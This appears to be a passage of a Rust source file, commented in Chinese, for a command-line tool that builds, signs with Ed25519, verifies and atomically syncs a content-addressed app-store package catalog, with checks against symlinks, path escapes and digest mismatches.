// SPDX-License-Identifier: AGPL-3.0-only
//! `zapctl catalog` —— 把应用商店源目录（现有 git checkout）打成**可签名、可离线分发**的发布物。
//!
//! 子命令：
//! - `build`：扫源目录 → 每包一棵不可变树 → `blobs/<aa>/<digest>.tar.gz` + `index.json`
//! - `sign`：对 `index.json` 原始字节做 Ed25519 分离签名 → `index.json.sig`（hex）
//! - `verify`：索引自洽 + blob 摘要相符 + tar 内容逐文件等于清单（可选验签）
//! - `keygen`：生成一对目录签名密钥（公钥 pin 进面板，私钥进 CI）
//!
//! **不改作者侧工作流**：appstore 仓库照旧用 git 写、照旧是 `<category>/<pkg>/{app.yaml,*.sh}`，
//! 这一步只是给已有内容加一层「可校验的产物」。消费侧说明见 `zap_proto::catalog` 模块文档。
//!
//! 密钥与 `zapd::zap::release_key` 同源（Ed25519；签名对象是文件原始字节；签名以 hex 文本落盘），
//! 因此不需要新增一次密钥仪式，也不会让面板出现两条互不相干的信任根。

use std::collections::BTreeMap;
use std::fs;
use std::io::{Read, Write};
use std::path::{Path, PathBuf};

use clap::Subcommand;
use ed25519_dalek::{Signer, SigningKey};
use flate2::Compression;
use flate2::read::GzDecoder;
use flate2::write::GzEncoder;
use serde_json::Value;
use zap_proto::catalog::{
    self as cat, CATEGORIES, FileEntry, Index, KeyEntry, KeysFile, blob_object, exec_mode,
    mode_bits, sha256_hex, tree_digest,
};

/// 包目录的判定依据：有这个文件才算一个包。
const APP_YAML: &str = "app.yaml";

#[derive(Subcommand)]
pub enum CatalogCommand {
    /// 从源目录构建 catalog 发布物（index.json + blobs/）
    Build {
        /// 源目录：其下为 `<category>/<pkg>/{app.yaml,install.sh,...}`
        #[arg(long)]
        src: PathBuf,
        /// 输出目录（不存在则创建）
        #[arg(long)]
        out: PathBuf,
        /// 源 id，写入 index.repo
        #[arg(long, default_value = "appstore")]
        repo: String,
        /// 全包统一的最低面板版本；app.yaml 里的 `min_zap` 优先
        #[arg(long)]
        min_zap: Option<String>,
        /// 固定 generated_at（Unix 秒）以产出可复现索引；缺省用当前时间
        #[arg(long)]
        at: Option<i64>,
        /// 构建完立即用该私钥签名 index.json
        #[arg(long)]
        key: Option<PathBuf>,
    },
    /// 校验 catalog 目录：索引自洽、blob 摘要、tar 内容等于逐文件清单
    Verify {
        /// catalog 目录（含 index.json 与 blobs/）
        #[arg(default_value = ".")]
        dir: PathBuf,
        /// 同时验签：公钥集文件（缺省找 `<dir>/keys.json`）
        #[arg(long)]
        keys: Option<PathBuf>,
        /// 同时验签：直接给 Ed25519 公钥 hex
        #[arg(long)]
        pubkey: Option<String>,
    },
    /// 用索引校验一份源目录（git checkout / 解包目录）是否与发布物一致：篡改检测的最小可用形态
    CheckTree {
        /// catalog 目录（含 index.json）
        #[arg(long)]
        catalog: PathBuf,
        /// 待校验的源目录（现有 git 工作树即可，无需 .git）
        #[arg(long)]
        src: PathBuf,
        /// 只查某个包（`<category>/<name>`）
        #[arg(long)]
        pkg: Option<String>,
    },
    /// 对已构建好的 catalog 目录签名（写 `<dir>/index.json.sig`）
    Sign {
        #[arg(default_value = ".")]
        dir: PathBuf,
        /// 私钥：PKCS#8 PEM、64 位 hex seed，或 32 字节裸文件
        #[arg(long)]
        key: PathBuf,
        /// 同时写出 `<dir>/keys.json`，方便第三方源自证公钥
        #[arg(long)]
        emit_keys: bool,
    },
    /// 从 catalog 源拉取并原子换入面板工作树（校验签名与逐文件摘要）
    Sync {
        /// catalog 源：本地目录、file:///… 或 https://…（含 index.json）
        #[arg(long)]
        base: String,
        /// 源 id（校验 index.repo）
        #[arg(long, default_value = "appstore")]
        repo: String,
        /// 落地的工作树路径，如 data/appstore/official
        #[arg(long)]
        dest: PathBuf,
        /// pin 的公钥集文件（缺省取源里的 keys.json）
        #[arg(long)]
        keys: Option<PathBuf>,
        /// 直接 pin Ed25519 公钥 hex（优先于 --keys）
        #[arg(long)]
        pubkey: Option<String>,
        /// 跳过验签，只按摘要安装（仅供本地开发）
        #[arg(long)]
        insecure: bool,
        /// 只比对不落盘
        #[arg(long)]
        dry_run: bool,
    },
    /// 生成目录签名密钥对（`.key` 权限 0600）
    Keygen {
        /// 输出目录
        #[arg(long)]
        out: PathBuf,
        /// 密钥名（也是文件名前缀）
        #[arg(long, default_value = "catalog")]
        name: String,
    },
}

pub fn dispatch(cmd: CatalogCommand) -> Result<(), String> {
    match cmd {
        CatalogCommand::Build {
            src,
            out,
            repo,
            min_zap,
            at,
            key,
        } => build(&src, &out, &repo, min_zap.as_deref(), at, key.as_deref()),
        CatalogCommand::Verify { dir, keys, pubkey } => verify(&dir, keys.as_deref(), pubkey),
        CatalogCommand::CheckTree { catalog, src, pkg } => check_tree(&catalog, &src, pkg),
        CatalogCommand::Sign {
            dir,
            key,
            emit_keys,
        } => sign(&dir, &key, emit_keys),
        CatalogCommand::Sync {
            base,
            repo,
            dest,
            keys,
            pubkey,
            insecure,
            dry_run,
        } => sync(
            &base,
            &repo,
            &dest,
            keys.as_deref(),
            pubkey,
            insecure,
            dry_run,
        ),
        CatalogCommand::Keygen { out, name } => keygen(&out, &name),
    }
}

// ── build ─────────────────────────────────────────────────────────────

fn build(
    src: &Path,
    out: &Path,
    repo: &str,
    min_zap: Option<&str>,
    at: Option<i64>,
    key: Option<&Path>,
) -> Result<(), String> {
    // 签名密钥先验一遍：否则可能写出"索引已落盘、签名失败"的半成品目录
    if let Some(k) = key {
        load_signing_key(k).map_err(|e| format!("签名密钥不可用（先别构建）：{e}"))?;
    }
    if !src.is_dir() {
        return Err(format!("源目录不存在: {}", src.display()));
    }
    fs::create_dir_all(out).map_err(|e| format!("创建输出目录失败: {e}"))?;

    let mut packages = Vec::new();
    let mut skipped: Vec<String> = Vec::new();
    for category in CATEGORIES {
        let dir = src.join(category);
        let Ok(rd) = fs::read_dir(&dir) else { continue };
        let mut pkgs: Vec<PathBuf> = rd
            .filter_map(|e| e.ok().map(|e| e.path()))
            .filter(|p| p.is_dir() && p.file_name().map(|n| n != ".git").unwrap_or(false))
            .collect();
        // 目录序固定，产出才可复现
        pkgs.sort();
        for p in pkgs {
            if !p.join(APP_YAML).is_file() {
                skipped.push(p.to_string_lossy().into_owned());
                continue;
            }
            packages.push(build_package(src, out, &p, category, min_zap)?);
        }
    }
    packages.sort_by(|a, b| a.pkg_path.cmp(&b.pkg_path));

    let index = Index {
        schema: cat::SCHEMA,
        repo: repo.to_string(),
        generated_at: at.unwrap_or_else(|| chrono::Utc::now().timestamp()),
        generator: format!("zapctl {}", env!("CARGO_PKG_VERSION")),
        packages,
    };

    // 发布端就拦住自相矛盾的索引，别等面板安装时才报错
    let problems = index.problems();
    if !problems.is_empty() {
        return Err(format!(
            "索引校验未通过（{} 项）：\n  {}",
            problems.len(),
            problems.join("\n  ")
        ));
    }

    let bytes = index.canonical();
    write_atomic(&out.join(cat::INDEX_FILE), &bytes)?;
    let files: usize = index.packages.iter().map(|p| p.files.len()).sum();
    let blob_bytes: u64 = index.packages.iter().map(|p| p.blob_size).sum();
    println!(
        "catalog 已生成：{} 个包 / {} 个文件，blobs {:.1} KB，index.json {:.1} KB → {}",
        index.packages.len(),
        files,
        blob_bytes as f64 / 1024.0,
        bytes.len() as f64 / 1024.0,
        out.display()
    );
    if !skipped.is_empty() {
        println!(
            "跳过 {} 个无 {APP_YAML} 的目录：{}",
            skipped.len(),
            skipped.join(", ")
        );
    }
    if let Some(k) = key {
        // 签名的同时写出 keys.json：目录自带公钥集，面板仍以自己的 pin 为准
        sign(out, k, true)?;
    }
    Ok(())
}

fn build_package(
    root: &Path,
    out: &Path,
    dir: &Path,
    category: &str,
    min_zap: Option<&str>,
) -> Result<cat::Package, String> {
    let mut contents: BTreeMap<String, (u32, Vec<u8>)> = BTreeMap::new();
    let mut updated: i64 = 0;
    walk(dir, dir, &mut contents, &mut updated)?;

    let files = file_list(&contents);

    let raw_yaml = contents
        .get(APP_YAML)
        .map(|(_, d)| d.clone())
        .ok_or_else(|| format!("{}: 缺少 {APP_YAML}", dir.display()))?;
    let y: serde_yaml::Value = serde_yaml::from_slice(&raw_yaml)
        .map_err(|e| format!("{}: {APP_YAML} 解析失败: {e}", dir.display()))?;
    let yaml_json = yaml_to_json(&y);
    if !yaml_json.is_object() {
        return Err(format!("{}: {APP_YAML} 顶层不是映射", dir.display()));
    }

    let digest = tree_digest(&files);
    let blob = blob_object(&digest);
    let payload = tar_gz(&contents)?;
    write_atomic(&out.join(&blob), &payload)?;

    let name = dir
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_default();
    let pkg_path = dir
        .strip_prefix(root)
        .map(|p| p.to_string_lossy().replace('\\', "/"))
        .unwrap_or_else(|_| format!("{category}/{name}"));

    Ok(cat::Package {
        pkg_path,
        category: category.to_string(),
        title: str_field(&yaml_json, "title").unwrap_or_else(|| name.clone()),
        description: str_field(&yaml_json, "description").unwrap_or_default(),
        versions: cat::versions_of(&yaml_json),
        app_yaml: yaml_json.clone(),
        digest,
        blob: blob.clone(),
        blob_sha256: sha256_hex(&payload),
        blob_size: payload.len() as u64,
        files,
        min_zap: str_field(&yaml_json, "min_zap").or_else(|| min_zap.map(str::to_string)),
        updated_at: updated,
    })
}

/// 递归收集包目录内容。跳过 `.git`；**符号链接一律拒绝**——商店包最终会被 root 解包执行，
/// 链接是逃逸出包目录的现成通道。
fn walk(
    base: &Path,
    dir: &Path,
    out: &mut BTreeMap<String, (u32, Vec<u8>)>,
    updated: &mut i64,
) -> Result<(), String> {
    let mut entries: Vec<PathBuf> = fs::read_dir(dir)
        .map_err(|e| format!("读取 {} 失败: {e}", dir.display()))?
        .filter_map(|e| e.ok().map(|e| e.path()))
        .collect();
    entries.sort();
    for p in entries {
        let fname = p
            .file_name()
            .map(|n| n.to_string_lossy().into_owned())
            .unwrap_or_default();
        if fname == ".git" {
            continue;
        }
        let md = fs::symlink_metadata(&p).map_err(|e| format!("stat 失败: {e}"))?;
        if md.file_type().is_symlink() {
            return Err(format!(
                "{}: 不支持符号链接（解包方无法安全处理）",
                p.display()
            ));
        }
        if md.is_dir() {
            walk(base, &p, out, updated)?;
            continue;
        }
        if !md.is_file() {
            return Err(format!("{}: 非常规文件", p.display()));
        }
        let data = fs::read(&p).map_err(|e| format!("读取 {} 失败: {e}", p.display()))?;
        let rel = p
            .strip_prefix(base)
            .map_err(|_| format!("{}: 不在包目录内", p.display()))?
            .to_string_lossy()
            .replace('\\', "/");
        if !cat::is_safe_rel(&rel) {
            return Err(format!("{}: 路径不安全: {rel}", p.display()));
        }
        *updated = (*updated).max(mtime_secs(&md));
        out.insert(rel, (unix_mode(&md), data));
    }
    Ok(())
}

fn mtime_secs(md: &fs::Metadata) -> i64 {
    md.modified()
        .ok()
        .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0)
}

fn unix_mode(md: &fs::Metadata) -> u32 {
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        md.permissions().mode()
    }
    #[cfg(not(unix))]
    {
        let _ = md;
        0o644
    }
}

/// 确定性 tar.gz：条目按路径序、mtime/uid/gid/owner 归零、mode 只留可执行位。
/// 同内容重复构建必须得到逐字节相同的 blob，否则内容寻址没有意义。
fn tar_gz(entries: &BTreeMap<String, (u32, Vec<u8>)>) -> Result<Vec<u8>, String> {
    let enc = GzEncoder::new(Vec::new(), Compression::best());
    let mut tb = tar::Builder::new(enc);
    tb.mode(tar::HeaderMode::Deterministic);
    for (path, (mode, data)) in entries {
        let mut h = tar::Header::new_ustar();
        h.set_entry_type(tar::EntryType::Regular);
        h.set_path(path).map_err(|e| format!("tar 路径失败: {e}"))?;
        h.set_mode(mode_bits(exec_mode(*mode)));
        h.set_size(data.len() as u64);
        h.set_mtime(0);
        h.set_uid(0);
        h.set_gid(0);
        h.set_username("")
            .map_err(|e| format!("tar username 失败: {e}"))?;
        h.set_groupname("")
            .map_err(|e| format!("tar groupname 失败: {e}"))?;
        // 手写 header 必须自己算校验和，否则解包端报 "numeric field was not a number"
        h.set_cksum();
        tb.append(&h, std::io::Cursor::new(data))
            .map_err(|e| format!("tar 写入失败: {e}"))?;
    }
    let enc = tb.into_inner().map_err(|e| format!("tar 收尾失败: {e}"))?;
    enc.finish().map_err(|e| format!("gzip 收尾失败: {e}"))
}

// ── verify ────────────────────────────────────────────────────────────

fn verify(dir: &Path, keys: Option<&Path>, pubkey: Option<String>) -> Result<(), String> {
    let index_path = dir.join(cat::INDEX_FILE);
    let raw =
        fs::read(&index_path).map_err(|e| format!("读取 {} 失败: {e}", index_path.display()))?;
    let index = Index::parse(&raw)?;

    let mut problems = index.problems();
    // 签名字节一致性：文件必须逐字节等于 canonical()，否则「验过的字节」≠「装的字节」
    if raw != index.canonical() {
        problems.push(
            "index.json 的字节与 canonical 写法不一致（被格式化工具改过 / 加了尾换行？）"
                .to_string(),
        );
    }

    let mut file_count = 0usize;
    for p in &index.packages {
        let blob_path = dir.join(&p.blob);
        let data = match fs::read(&blob_path) {
            Ok(d) => d,
            Err(e) => {
                problems.push(format!("{}: 读取 blob 失败: {e}", p.pkg_path));
                continue;
            }
        };
        if data.len() as u64 != p.blob_size {
            problems.push(format!(
                "{}: blob 大小 {} 与索引记录 {} 不符",
                p.pkg_path,
                data.len(),
                p.blob_size
            ));
        }
        if sha256_hex(&data) != p.blob_sha256 {
            problems.push(format!("{}: blob sha256 与索引不符", p.pkg_path));
            continue;
        }
        match tar_listing(&data) {
            Ok(got) => problems.extend(compare_listing(&p.pkg_path, &p.files, &got)),
            Err(e) => problems.push(format!("{}: 解 tar 失败: {e}", p.pkg_path)),
        }
        file_count += p.files.len();
    }

    if !problems.is_empty() {
        return Err(format!(
            "catalog 校验未通过（{} 项）：\n  {}",
            problems.len(),
            problems.join("\n  ")
        ));
    }
    println!(
        "catalog 内容校验通过：{} 个包 / {} 个文件（repo={}，generated_at={}）",
        index.packages.len(),
        file_count,
        index.repo,
        index.generated_at
    );

    // 验签是独立一步：没有公钥时如实说明，绝不把「没验」当成「验过」
    let sig_path = dir.join(cat::SIG_FILE);
    let Some(hex_sig) = read_if_exists(&sig_path) else {
        println!("未签名（缺 {}）：仅完成内容校验", cat::SIG_FILE);
        return Ok(());
    };
    let mut list = Vec::new();
    if let Some(pk) = pubkey.filter(|s| !s.trim().is_empty()) {
        list.push(KeyEntry {
            id: "cli".into(),
            algo: "ed25519".into(),
            public: pk.trim().to_lowercase(),
            name: "命令行传入".into(),
        });
    }
    if list.is_empty() {
        let kf = keys
            .map(PathBuf::from)
            .unwrap_or_else(|| dir.join(cat::KEYS_FILE));
        match read_if_exists(&kf) {
            Some(s) => {
                list = serde_json::from_str::<KeysFile>(&s)
                    .map_err(|e| format!("解析 {} 失败: {e}", kf.display()))?
                    .keys
            }
            None => {
                return Err(format!(
                    "存在签名但找不到公钥（{}），请用 --pubkey 或 --keys 指定",
                    kf.display()
                ));
            }
        }
    }
    match cat::verify_signature(&raw, &hex_sig, &list) {
        Ok(id) => println!("签名有效（公钥 {id}）"),
        Err(e) => return Err(format!("验签失败: {e}")),
    }
    Ok(())
}

fn tar_listing(data: &[u8]) -> Result<BTreeMap<String, (u32, u64, String)>, String> {
    let mut ar = tar::Archive::new(GzDecoder::new(data));
    let mut out = BTreeMap::new();
    for e in ar.entries().map_err(|e| format!("tar 打开失败: {e}"))? {
        let mut e = e.map_err(|e| format!("tar 条目错误: {e}"))?;
        let path = e
            .path()
            .map_err(|e| format!("tar 路径错误: {e}"))?
            .to_string_lossy()
            .replace('\\', "/");
        let mode = e.header().mode().unwrap_or(0o644);
        let mut buf = Vec::new();
        e.read_to_end(&mut buf)
            .map_err(|e| format!("tar 读取失败: {e}"))?;
        let size = buf.len() as u64;
        out.insert(path, (exec_mode(mode), size, sha256_hex(&buf)));
    }
    Ok(out)
}

/// 逐文件比对：缺文件 / 多文件 / 内容不符 / 权限不符都要单独报出来。
fn compare_listing(
    pkg: &str,
    want: &[FileEntry],
    got: &BTreeMap<String, (u32, u64, String)>,
) -> Vec<String> {
    let mut out = Vec::new();
    for f in want {
        match got.get(&f.path) {
            None => out.push(format!("{pkg}: blob 里缺少 {}", f.path)),
            Some((mode, size, sha)) => {
                if *sha != f.sha256 {
                    out.push(format!("{pkg}: {} 内容 sha256 与清单不符", f.path));
                }
                if *size != f.size {
                    out.push(format!(
                        "{pkg}: {} 大小 {size} 与清单 {} 不符",
                        f.path, f.size
                    ));
                }
                if *mode != exec_mode(f.mode) {
                    out.push(format!(
                        "{pkg}: {} 权限 {mode:o} 与清单 {:o} 不符",
                        f.path,
                        exec_mode(f.mode)
                    ));
                }
            }
        }
    }
    for path in got.keys() {
        if !want.iter().any(|f| &f.path == path) {
            out.push(format!("{pkg}: blob 里有清单外的 {path}"));
        }
    }
    out
}

// ── check-tree ────────────────────────────────────────────────────────

/// 用索引校验磁盘上的一棵源目录（现有 git 工作树即可，不需要 `.git`）。
///
/// 这是**阶段 1 的落点**：分发仍走 git，但装包前可以先比对再执行——上游被入侵、
/// 误 push、或本地工作树被改过，都会在这里被拦住，而不是等 root 脚本跑完才察觉。
fn check_tree(catalog: &Path, src: &Path, only: Option<String>) -> Result<(), String> {
    let index_path = catalog.join(cat::INDEX_FILE);
    let raw =
        fs::read(&index_path).map_err(|e| format!("读取 {} 失败: {e}", index_path.display()))?;
    let index = Index::parse(&raw)?;
    index.validate()?;

    let mut checked = 0usize;
    let mut bad: Vec<String> = Vec::new();
    let mut absent: Vec<String> = Vec::new();
    for p in &index.packages {
        if let Some(o) = &only
            && *o != p.pkg_path
        {
            continue;
        }
        let dir = src.join(&p.pkg_path);
        if !dir.join(APP_YAML).is_file() {
            absent.push(p.pkg_path.clone());
            continue;
        }
        let mut contents: BTreeMap<String, (u32, Vec<u8>)> = BTreeMap::new();
        let mut updated = 0i64;
        walk(&dir, &dir, &mut contents, &mut updated)?;
        let files = file_list(&contents);
        let got = tree_digest(&files);
        if got == p.digest {
            checked += 1;
        } else {
            bad.push(format!(
                "{}: 工作树摘要 {} ≠ 索引 {}",
                p.pkg_path,
                got.rsplit(':').next().unwrap_or("").get(..12).unwrap_or(""),
                p.digest
                    .rsplit(':')
                    .next()
                    .unwrap_or("")
                    .get(..12)
                    .unwrap_or("")
            ));
            bad.extend(diff_files(&p.pkg_path, &p.files, &files));
        }
    }
    if let Some(o) = &only
        && checked == 0
        && bad.is_empty()
        && absent.is_empty()
    {
        return Err(format!("索引里没有包 {o}"));
    }
    for m in &absent {
        bad.push(format!("{m}: 源目录里没有这个包（索引有，实际缺）"));
    }
    if bad.is_empty() {
        println!(
            "工作树与索引一致：{checked} 个包（源 {}，索引 repo={}）",
            src.display(),
            index.repo
        );
        Ok(())
    } else {
        Err(format!(
            "工作树与索引不一致（{} 项）：\n  {}",
            bad.len(),
            bad.join("\n  ")
        ))
    }
}

/// 工作树 vs 索引清单的逐项差异：缺文件、内容变了、权限变了、多出来的文件。
fn diff_files(pkg: &str, want: &[FileEntry], got: &[FileEntry]) -> Vec<String> {
    let mut out = Vec::new();
    for w in want {
        match got.iter().find(|g| g.path == w.path) {
            None => out.push(format!("{pkg}: 工作树缺少 {}", w.path)),
            Some(g) => {
                if g.sha256 != w.sha256 {
                    out.push(format!("{pkg}: {} 内容已被改动", w.path));
                }
                if g.mode != exec_mode(w.mode) {
                    out.push(format!(
                        "{pkg}: {} 权限 {:o} ≠ 索引 {:o}",
                        w.path,
                        g.mode,
                        exec_mode(w.mode)
                    ));
                }
            }
        }
    }
    for g in got {
        if !want.iter().any(|w| w.path == g.path) {
            out.push(format!("{pkg}: 工作树多出未登记的 {}", g.path));
        }
    }
    out
}

// ── sync ──────────────────────────────────────────────────────────────

/// catalog 的取数通道。
///
/// Phase 1 落地为本地目录（含 `file://`，即离线机房/内置发布物）；
/// `http(s)://` 走系统 `curl`——面板里的 install.sh 本来就依赖 curl，
/// 不为此给 zapctl 增加一个 TLS 依赖栈。
enum Source {
    Dir(PathBuf),
    Http(String),
}

fn open_source(raw: &str) -> Result<Source, String> {
    let t = raw.trim();
    if t.is_empty() {
        return Err("源地址为空".into());
    }
    if let Some(rest) = t.strip_prefix("file://") {
        return Ok(Source::Dir(PathBuf::from(rest)));
    }
    if t.starts_with("https://") || t.starts_with("http://") {
        return Ok(Source::Http(t.trim_end_matches('/').to_string()));
    }
    let p = PathBuf::from(t);
    if !p.is_dir() {
        return Err(format!("本地 catalog 目录不存在: {}", p.display()));
    }
    Ok(Source::Dir(p))
}

/// 取一个相对路径到 `dir` 下（保持相对层级），返回落地的本地路径。
fn fetch(src: &Source, rel: &str, dir: &Path) -> Result<PathBuf, String> {
    if !cat::is_safe_rel(rel) {
        return Err(format!("非法相对路径: {rel}"));
    }
    let out = dir.join(rel);
    match src {
        Source::Dir(base) => {
            let from = base.join(rel);
            if !from.is_file() {
                return Err(format!("源里缺少 {rel}"));
            }
            if let Some(parent) = out.parent() {
                fs::create_dir_all(parent).map_err(|e| format!("创建目录失败: {e}"))?;
            }
            // 直接引用本地文件即可，但为了后续统一按"临时目录里的一份副本"处理，复制一次
            fs::copy(&from, &out).map_err(|e| format!("复制 {rel} 失败: {e}"))?;
            Ok(out)
        }
        Source::Http(base) => {
            if let Some(parent) = out.parent() {
                fs::create_dir_all(parent).map_err(|e| format!("创建目录失败: {e}"))?;
            }
            let url = format!("{base}/{rel}");
            let tmp = out.with_extension("part");
            let st = std::process::Command::new("curl")
                .args(["-fsSL", "--retry", "2", "--max-time", "120", "-o"])
                .arg(&tmp)
                .arg(&url)
                .status()
                .map_err(|e| format!("调用 curl 失败（{}）: {e}", url))?;
            if !st.success() {
                let _ = fs::remove_file(&tmp);
                return Err(format!(
                    "下载失败 {url}（curl exit {}）",
                    st.code().unwrap_or(-1)
                ));
            }
            fs::rename(&tmp, &out).map_err(|e| format!("落盘 {rel} 失败: {e}"))?;
            Ok(out)
        }
    }
}

#[allow(clippy::too_many_arguments)]
fn sync(
    base: &str,
    repo: &str,
    dest: &Path,
    keys: Option<&Path>,
    pubkey: Option<String>,
    insecure: bool,
    dry_run: bool,
) -> Result<(), String> {
    if !cat::is_safe_rel(repo) {
        return Err(format!("非法源 id: {repo}"));
    }
    let src = open_source(base)?;
    let started = std::time::Instant::now();
    let parent = dest
        .parent()
        .filter(|p| !p.as_os_str().is_empty())
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from("."));
    fs::create_dir_all(&parent).map_err(|e| format!("创建 {parent:?} 失败: {e}"))?;
    let stamp = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let fetch_dir = parent.join(format!(
        ".{}.fetch-{}",
        dest.file_name().unwrap_or_default().to_string_lossy(),
        stamp
    ));
    let staging = parent.join(format!(
        "{}.staging-{}",
        dest.file_name().unwrap_or_default().to_string_lossy(),
        stamp
    ));
    let cleanup = |p: &Path| {
        let _ = fs::remove_dir_all(p);
    };

    let result = (|| -> Result<(usize, u64, String), String> {
        let index_path = fetch(&src, cat::INDEX_FILE, &fetch_dir)?;
        let raw = fs::read(&index_path).map_err(|e| format!("读取 index.json 失败: {e}"))?;
        let index = Index::parse(&raw)?;
        if raw != index.canonical() {
            return Err("index.json 字节与 canonical 不一致，拒绝使用".into());
        }
        let mut problems = index.problems();
        if index.repo != repo {
            problems.push(format!("索引 repo={} 与目标源 id={repo} 不符", index.repo));
        }
        if !problems.is_empty() {
            return Err(format!(
                "索引不自洽（{} 项）：\n  {}",
                problems.len(),
                problems.join("\n  ")
            ));
        }

        // 验签：缺签名/缺公钥一律失败，`--insecure` 才允许只按摘要安装
        if !insecure {
            let sig_path = match fetch(&src, cat::SIG_FILE, &fetch_dir) {
                Ok(p) => p,
                Err(e) => return Err(format!("{e}（未签名目录不可安装，确需使用加 --insecure）")),
            };
            let sig = fs::read_to_string(&sig_path).map_err(|e| format!("读取签名失败: {e}"))?;
            let mut list = Vec::new();
            if let Some(pk) = pubkey.filter(|s| !s.trim().is_empty()) {
                list.push(KeyEntry {
                    id: key_id(pk.trim()),
                    algo: "ed25519".into(),
                    public: pk.trim().to_lowercase(),
                    name: "命令行 pin".into(),
                });
            }
            if list.is_empty() {
                let kf = match keys {
                    Some(k) => PathBuf::from(k),
                    None => fetch(&src, cat::KEYS_FILE, &fetch_dir).unwrap_or_default(),
                };
                let text = read_if_exists(&kf)
                    .ok_or_else(|| format!("找不到公钥集 {kf:?}，用 --pubkey/--keys 指定"))?;
                list = serde_json::from_str::<KeysFile>(&text)
                    .map_err(|e| format!("解析 {kf:?} 失败: {e}"))?
                    .keys;
            }
            let id =
                cat::verify_signature(&raw, &sig, &list).map_err(|e| format!("验签失败: {e}"))?;
            println!("签名有效（公钥 {id}）");
        } else {
            println!("\x1b[0;33m[!]\x1b[0m --insecure：跳过验签，只校验内容摘要");
        }

        fs::create_dir_all(&staging).map_err(|e| format!("创建暂存目录失败: {e}"))?;
        let mut bytes = 0u64;
        for p in &index.packages {
            if !cat::is_safe_rel(&p.pkg_path) || !CATEGORIES.contains(&p.category.as_str()) {
                return Err(format!("索引里的包路径不合法: {}", p.pkg_path));
            }
            let blob_local = fetch(&src, &p.blob, &fetch_dir)?;
            let data = fs::read(&blob_local).map_err(|e| format!("读取 blob 失败: {e}"))?;
            if data.len() as u64 != p.blob_size || sha256_hex(&data) != p.blob_sha256 {
                return Err(format!("{}: blob 与索引摘要不符，拒绝解包", p.pkg_path));
            }
            let target = staging.join(&p.pkg_path);
            fs::create_dir_all(&target)
                .map_err(|e| format!("创建 {} 失败: {e}", target.display()))?;
            let mut ar = tar::Archive::new(GzDecoder::new(&data[..]));
            // unpack_in：条目路径越出包目录直接失败，不给符号链接/../ 留机会
            for e in ar
                .entries()
                .map_err(|e| format!("{}: 读 tar 失败: {e}", p.pkg_path))?
            {
                let mut e = e.map_err(|err| format!("{}: tar 条目错误: {err}", p.pkg_path))?;
                if !e
                    .unpack_in(&target)
                    .map_err(|err| format!("{}: 解包失败: {err}", p.pkg_path))?
                {
                    return Err(format!("{}: tar 条目越出包目录，拒绝解包", p.pkg_path));
                }
            }
            // 解出来的树必须与索引逐文件一致：这一步同时挡住符号链接、越权路径与多余文件
            let files = {
                let mut m: BTreeMap<String, (u32, Vec<u8>)> = BTreeMap::new();
                let mut upd = 0i64;
                walk(&target, &target, &mut m, &mut upd)?;
                file_list(&m)
            };
            if files.is_empty() {
                return Err(format!("{}: 解包后为空", p.pkg_path));
            }
            if !files.iter().any(|f| f.path == APP_YAML) {
                return Err(format!("{}: 解包后缺少 {APP_YAML}", p.pkg_path));
            }
            if tree_digest(&files) != p.digest {
                return Err(format!(
                    "{}: 解包摘要与索引不符（索引 {}，实际 {}）",
                    p.pkg_path,
                    p.digest
                        .rsplit(':')
                        .next()
                        .unwrap_or("")
                        .get(..12)
                        .unwrap_or(""),
                    tree_digest(&files)
                        .rsplit(':')
                        .next()
                        .unwrap_or("")
                        .get(..12)
                        .unwrap_or("")
                ));
            }
            bytes += data.len() as u64;
        }
        Ok((index.packages.len(), bytes, sha256_hex(&raw)))
    })();

    let (pkgs, blob_bytes, index_sha) = match result {
        Ok(v) => v,
        Err(e) => {
            cleanup(&fetch_dir);
            cleanup(&staging);
            return Err(e);
        }
    };

    if dry_run {
        let report = diff_trees(dest, &staging);
        cleanup(&fetch_dir);
        cleanup(&staging);
        match report {
            None => println!("dry-run：目标已是最新（{} 个包，索引 {index_sha}）", pkgs),
            Some(list) => {
                println!(
                    "dry-run：目标与 catalog 有差异（{} 项），未做任何修改：",
                    list.len()
                );
                for l in list {
                    println!("  {l}");
                }
            }
        }
        return Ok(());
    }

    // 原子换树：面板读到的工作树要么是旧的完整版本，要么是校验通过的完整版本
    let old = parent.join(format!(
        ".{}.old-{}",
        dest.file_name().unwrap_or_default().to_string_lossy(),
        stamp
    ));
    if dest.exists() {
        fs::rename(dest, &old).map_err(|e| format!("暂存旧目录失败: {e}"))?;
    }
    if let Err(e) = fs::rename(&staging, dest) {
        let _ = fs::rename(&old, dest);
        cleanup(&staging);
        cleanup(&fetch_dir);
        return Err(format!("换入新目录失败: {e}"));
    }
    cleanup(&old);
    cleanup(&fetch_dir);
    println!(
        "已安装 catalog：{} 个包 / blobs {:.1} KB → {}（{}）",
        pkgs,
        blob_bytes as f64 / 1024.0,
        dest.display(),
        format_duration(started.elapsed().as_millis() as u64)
    );
    println!(
        "索引 sha256: {}（store.yaml 的 ref 建议记为 catalog-{}）",
        index_sha,
        &index_sha[..12]
    );
    Ok(())
}

fn format_duration(ms: u64) -> String {
    if ms < 1000 {
        format!("{ms}ms")
    } else {
        format!("{}.{:03}s", ms / 1000, ms % 1000)
    }
}

/// 两棵目录树（同一套包路径）逐项对比，用于 dry-run 与事后漂移检查。
fn diff_trees(a: &Path, b: &Path) -> Option<Vec<String>> {
    let mut out = Vec::new();
    for category in CATEGORIES {
        let Ok(rd) = fs::read_dir(a.join(category)) else {
            continue;
        };
        for e in rd.filter_map(|x| x.ok()) {
            let pa = e.path();
            if !pa.join(APP_YAML).is_file() {
                continue;
            }
            let rel = pa
                .strip_prefix(a)
                .ok()?
                .to_string_lossy()
                .replace('\\', "/");
            let pb = b.join(&rel);
            let da = tree_digest(&tree_of(&pa)?);
            let Some(db) = tree_of(&pb) else {
                out.push(format!("{rel}: 目标缺少该包"));
                continue;
            };
            if da != tree_digest(&db) {
                out.push(format!("{rel}: 内容不同"));
            }
        }
    }
    if out.is_empty() { None } else { Some(out) }
}

fn tree_of(dir: &Path) -> Option<Vec<FileEntry>> {
    let mut m = BTreeMap::new();
    let mut upd = 0i64;
    walk(dir, dir, &mut m, &mut upd).ok()?;
    Some(file_list(&m))
}

